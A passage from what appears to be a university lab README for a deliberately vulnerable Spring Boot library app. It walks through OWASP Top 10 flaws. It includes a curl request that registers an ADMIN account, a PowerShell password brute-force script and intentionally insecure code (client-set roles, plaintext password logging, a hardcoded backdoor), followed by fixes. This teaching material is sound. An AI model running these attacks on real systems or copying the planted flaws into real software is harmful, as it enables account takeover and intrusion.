**Concept**: The registration endpoint accepts a `role` field from the client, allowing users to assign themselves any role.

**Vulnerable Code** (AuthController.java):
```java
Role role = request.getRole() != null ? request.getRole() : Role.USER;
// Client-controlled role accepted without validation!
```

**Attack**:

```powershell
curl -X POST http://localhost:8080/api/auth/register `
    -H "Content-Type: application/json" `
    -d '{
        "username": "attacker",
        "password": "anything",
        "email": "attacker@evil.com",
        "role": "ADMIN"
    }'
```

**Result**: Attacker is now an administrator!

---

### Attack 3: Brute Force Attack (No Rate Limiting)

**What is Brute Force?**

A brute force attack tries many passwords systematically until finding the correct one. Without rate limiting, attackers can try thousands of passwords per second.

**What is Rate Limiting?**

Rate limiting restricts how many requests a client can make in a time period. For example: "Maximum 5 login attempts per minute."

**Attack Script**:

```powershell
# Common passwords to try
$passwords = @(
    "admin", "admin123", "password", "password1", "123456",
    "admin1234", "root", "administrator", "letmein", "welcome"
)

foreach ($pwd in $passwords) {
    $body = @{username="admin"; password=$pwd} | ConvertTo-Json
    
    try {
        $response = Invoke-RestMethod -Uri "http://localhost:8080/api/auth/login" `
            -Method POST -Body $body -ContentType "application/json" `
            -ErrorAction Stop
        
        if ($response.token) {
            Write-Host "SUCCESS! Password found: $pwd" -ForegroundColor Green
            Write-Host "Token: $($response.token)"
            break
        }
    } catch {
        Write-Host "Failed: $pwd" -ForegroundColor Red
    }
}
```

**Real-World Considerations**:
- Tools like Hydra can try millions of passwords
- Without rate limiting, success is just a matter of time
- Weak passwords fall within seconds

---

### Attack 4: Token Theft and Reuse

**Concept**: Tokens in this application never expire. A stolen token remains valid indefinitely.

**Scenario**:
1. User logs in and receives token
2. Attacker intercepts token (via network sniffing, XSS, etc.)
3. Attacker uses token forever, even after user "logs out"

**Why Token Expiration Matters**:
- Limits window of opportunity for attackers
- Forces re-authentication periodically
- Reduces impact of token theft

---

## A09:2025 - Security Logging and Monitoring Failures

### Observation: Passwords in Logs

**Concept**: This application logs passwords in plaintext, visible to anyone with log access.

**Vulnerable Code** (UserService.java):
```java
log.info("Username: {}", username);
log.info("Password: {}", password);  // NEVER DO THIS!
```

**How to Observe**:

1. Watch the console output while running the application
2. Perform a login:

```powershell
curl -X POST http://localhost:8080/api/auth/login `
    -H "Content-Type: application/json" `
    -d '{"username":"admin","password":"admin123"}'
```

3. See in console:
```
================================================================
 LOGIN ATTEMPT
================================================================
 Username: admin
 Password: admin123    <-- PLAINTEXT PASSWORD IN LOGS!
================================================================
```

**Who Can Access Logs?**
- System administrators
- DevOps engineers
- Log aggregation services (Splunk, ELK, etc.)
- Backup systems
- Anyone who compromises the server

---

## 🛡️ How to Fix (Remediation Guide)

### Fixing A01:2025 - Broken Access Control

**Current Vulnerable Code**:
```java
.authorizeHttpRequests(auth -> auth
    .requestMatchers("/api/admin/**").permitAll()  // WRONG!
    .anyRequest().permitAll()  // WRONG!
)
```

**Secure Code**:
```java
.authorizeHttpRequests(auth -> auth
    // Public endpoints
    .requestMatchers("/api/auth/**").permitAll()
    .requestMatchers("/api/books/search/**").permitAll()
    .requestMatchers(HttpMethod.GET, "/api/books/**").permitAll()
    
    // Admin-only endpoints
    .requestMatchers("/api/admin/**").hasRole("ADMIN")
    
    // Authenticated users
    .anyRequest().authenticated()
)
```

**Fixing IDOR - Add Ownership Verification**:
```java
public Loan returnBook(Long loanId, User currentUser) {
    Loan loan = loanRepository.findById(loanId)
        .orElseThrow(() -> new RuntimeException("Loan not found"));
    
    // VERIFY OWNERSHIP!
    if (!loan.getUser().getId().equals(currentUser.getId()) 
            && currentUser.getRole() != Role.ADMIN) {
        throw new AccessDeniedException("You can only return your own loans");
    }
    
    // ... proceed with return
}
```

---

### Fixing A02:2025 - Cryptographic Failures

**Replace MD5 with BCrypt**:

```java
@Bean
public PasswordEncoder passwordEncoder() {
    // BCrypt automatically:
    // - Uses a secure random salt
    // - Is intentionally slow (work factor)
    // - Produces unique hashes for same password
    return new BCryptPasswordEncoder();
}
```

**Never Expose Password Hashes in API**:

```java
// Create a DTO that excludes password
public class UserResponse {
    private Long id;
    private String username;
    private String email;
    private Role role;
    // NO password field!
}
```

---

### Fixing A03:2025 - SQL Injection

**Use Parameterized Queries**:

```java
// Option 1: JPA Repository (Recommended)
public List<Book> searchByTitle(String title) {
    return bookRepository.findByTitleContainingIgnoreCase(title);
}

// Option 2: JPQL with Parameters
public List<Book> searchByTitle(String title) {
    String jpql = "SELECT b FROM Book b WHERE LOWER(b.title) LIKE LOWER(:title)";
    return entityManager.createQuery(jpql, Book.class)
        .setParameter("title", "%" + title + "%")
        .getResultList();
}

// Option 3: Criteria API
public List<Book> searchByTitle(String title) {
    CriteriaBuilder cb = entityManager.getCriteriaBuilder();
    CriteriaQuery<Book> query = cb.createQuery(Book.class);
    Root<Book> book = query.from(Book.class);
    
    query.where(cb.like(cb.lower(book.get("title")), 
                        "%" + title.toLowerCase() + "%"));
    
    return entityManager.createQuery(query).getResultList();
}
```

---

### Fixing A05:2025 - Security Misconfiguration

**application.properties**:
```properties
# Disable H2 Console in production
spring.h2.console.enabled=false

# Limit Actuator exposure
management.endpoints.web.exposure.include=health,info
management.endpoint.health.show-details=when_authorized

# Hide error details
server.error.include-stacktrace=never
server.error.include-message=never
server.error.include-binding-errors=never
server.error.include-exception=false
```

**Security Headers**:
```java
.headers(headers -> headers
    .frameOptions(frame -> frame.deny())  // Prevent clickjacking
    .contentSecurityPolicy(csp -> csp.policyDirectives("default-src 'self'"))
    .httpStrictTransportSecurity(hsts -> hsts.includeSubDomains(true))
)
```

---

### Fixing A07:2025 - Authentication Failures

**Remove Hardcoded Backdoor**:
```java
// DELETE THIS ENTIRE BLOCK:
if ("superadmin".equals(request.getUsername()) 
        && "password".equals(request.getPassword())) {
    // ... backdoor code
}
```

**Don't Accept Role from Client**:
```java
public User register(String username, String password, String email) {
    User user = new User();
    user.setUsername(username);
    user.setPassword(passwordEncoder.encode(password));
    user.setEmail(email);
    user.setRole(Role.USER);  // ALWAYS default to USER
    return userRepository.save(user);
}
```

**Add Token Expiration**:
```java
public class TokenInfo {
    private String username;
    private Instant expiresAt;
    
    public boolean isExpired() {
        return Instant.now().isAfter(expiresAt);
    }
}

public String generateToken(String username) {
    String token = UUID.randomUUID().toString();
    TokenInfo info = new TokenInfo(username, Instant.now().plusSeconds(3600)); // 1 hour
    tokenToInfo.put(token, info);
    return token;
}
```

**Add Rate Limiting** (using Bucket4j or similar):
```java
@PostMapping("/login")
@RateLimiter(name = "loginLimiter", fallbackMethod = "loginFallback")
public ResponseEntity<?> login(@RequestBody LoginRequest request) {
    // ... login logic
}

public ResponseEntity<?> loginFallback(LoginRequest request, Exception e) {
    return ResponseEntity.status(429)
        .body("Too many login attempts. Please try again later.");
}
```

---

### Fixing A09:2025 - Security Logging and Monitoring Failures

**Never Log Sensitive Data**:
```java
// WRONG:
log.info("Login attempt - username: {}, password: {}", username, password);

// CORRECT:
log.info("Login attempt for user: {}", username);
// Log success/failure, but NEVER the password

// For debugging (if absolutely necessary):
log.debug("Password length: {}", password.length());  // Only length, never content
```

**What to Log**:
- Authentication successes and failures (without passwords)
- Authorization failures
- Input validation failures
- Security-relevant configuration changes
- Account lockouts

---

## 📁 Project Structure

```
src/main/java/it/unicas/spring/owasp/
│
├── OwaspApplication.java              # Application entry point
│
├── DataInitializer.java               # Initializes test data
│   └── [A07:2025] Creates users with weak passwords
│
├── controller/                        # REST API endpoints
│   ├── AdminController.java           # Admin operations
│   │   ├── [A01:2025] No authentication required
│   │   └── [A02:2025] Exposes password hashes
│   │
│   ├── AuthController.java            # Login and registration
│   │   ├── [A02:2025] Returns password hash in response
│   │   ├── [A07:2025] Hardcoded backdoor
│   │   ├── [A07:2025] No rate limiting
│   │   └── [A07:2025] Accepts role from client
│   │
│   ├── BookController.java            # Book catalog operations
│   │   ├── [A01:2025] No authorization for modifications
│   │   └── [A03:2025] SQL Injection in search
│   │
│   └── LoanController.java            # Loan management
│       └── [A01:2025] IDOR vulnerabilities
│
├── dto/                               # Data Transfer Objects
│   ├── LoginRequest.java              # Login request body
│   ├── LoginResponse.java             # Login response with token
│   ├── LoanRequest.java               # Loan creation request
│   └── RegisterRequest.java           # Registration request
│       └── [A07:2025] Contains role field (privilege escalation)
│
├── model/                             # JPA Entities
│   ├── Book.java                      # Book entity
│   ├── Loan.java                      # Loan entity
│   ├── Role.java                      # User roles enum
│   └── User.java                      # User entity
│       └── [A02:2025] Stores MD5 hash
│
├── repository/                        # Data Access Layer
│   ├── BookRepository.java            # Book CRUD operations
│   ├── LoanRepository.java            # Loan CRUD operations
│   └── UserRepository.java            # User CRUD operations
│
├── security/                          # Security components
│   ├── Md5PasswordEncoder.java        # Password encoder
│   │   └── [A02:2025] Uses broken MD5 algorithm
│   │
│   ├── SecurityConfig.java            # Security configuration
│   │   ├── [A01:2025] Permits all requests
│   │   └── [A05:2025] CSRF and frame protection disabled
│   │
│   ├── TokenAuthFilter.java           # Token authentication filter
│   │
│   └── TokenStore.java                # Token storage
│       └── [A07:2025] No token expiration
│
└── service/                           # Business logic
    ├── BookService.java               # Book operations
    │   └── [A03:2025] SQL Injection vulnerability
    │
    ├── LoanService.java               # Loan operations
    │   └── [A01:2025] No ownership verification
    │
    └── UserService.java               # User operations
        └── [A09:2025] Logs passwords in plaintext
```

---

## 📖 Glossary

| Term | Definition |
|------|------------|
| **API** | Application Programming Interface - a set of rules for software communication |
| **Authentication** | Process of verifying identity ("Who are you?") |
| **Authorization** | Process of verifying permissions ("What can you do?") |
| **Backdoor** | Hidden method to bypass normal authentication |
| **BCrypt** | Secure password hashing algorithm with built-in salt |
| **Brute Force** | Attack that tries all possible combinations |
| **CSRF** | Cross-Site Request Forgery - attack that tricks users into performing unwanted actions |
| **CVE** | Common Vulnerabilities and Exposures - standardized vulnerability identifiers |
| **DTO** | Data Transfer Object - object used to transfer data between layers |
| **Hash** | One-way function that converts data to fixed-size output |
| **IDOR** | Insecure Direct Object Reference - accessing objects via manipulated IDs |
| **Injection** | Attack that inserts malicious code into queries |
| **JPA** | Java Persistence API - Java specification for ORM |
| **JWT** | JSON Web Token - compact token format for authentication |
| **MD5** | Message Digest 5 - broken cryptographic hash function |
| **MFA** | Multi-Factor Authentication - using multiple verification methods |
| **ORM** | Object-Relational Mapping - converting between objects and database |
| **OWASP** | Open Web Application Security Project |
| **Privilege Escalation** | Gaining higher access than authorized |
| **Rainbow Table** | Precomputed table for reversing hash functions |
| **Rate Limiting** | Restricting request frequency |
| **REST** | Representational State Transfer - architectural style for APIs |
| **Salt** | Random data added to passwords before hashing |
| **SQL** | Structured Query Language - database query language |
| **Token** | Credential representing authentication state |
| **UNION** | SQL operator to combine result sets |
| **XSS** | Cross-Site Scripting - injecting client-side scripts |

---

## 📚 Additional Resources

### OWASP Resources
- [OWASP Top 10 (2025)](https://owasp.org/Top10/)
- [OWASP Cheat Sheet Series](https://cheatsheetseries.owasp.org/)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)
- [OWASP ASVS](https://owasp.org/www-project-application-security-verification-standard/)

### Spring Security
- [Spring Security Reference](https://docs.spring.io/spring-security/reference/)
- [Spring Security Architecture](https://spring.io/guides/topicals/spring-security-architecture)

### Tools
- [CrackStation](https://crackstation.net/) - Hash cracking (for educational testing)
- [Postman](https://www.postman.com/) - API testing
- [Burp Suite](https://portswigger.net/burp) - Web security testing
- [OWASP ZAP](https://www.zaproxy.org/) - Free security scanner

### Books
- "The Web Application Hacker's Handbook" by Dafydd Stuttard
- "OWASP Testing Guide" (free online)
- "Spring Security in Action" by Laurentiu Spilca

---

## ⚠️ Legal Disclaimer

This project is **exclusively for educational purposes**. The techniques demonstrated must only be used in controlled, authorized environments.

**Unauthorized access to computer systems is illegal** under laws including:
- Computer Fraud and Abuse Act (USA)
- Computer Misuse Act (UK)
- GDPR (European Union)
- And many other national laws

Only test these techniques on:
- This application running locally
- Systems you own
- Systems where you have explicit written permission

---

**Author**: Security Laboratory - University of Cassino  
**Course**: Design Patterns & Security  
**Academic Year**: 2025-2026

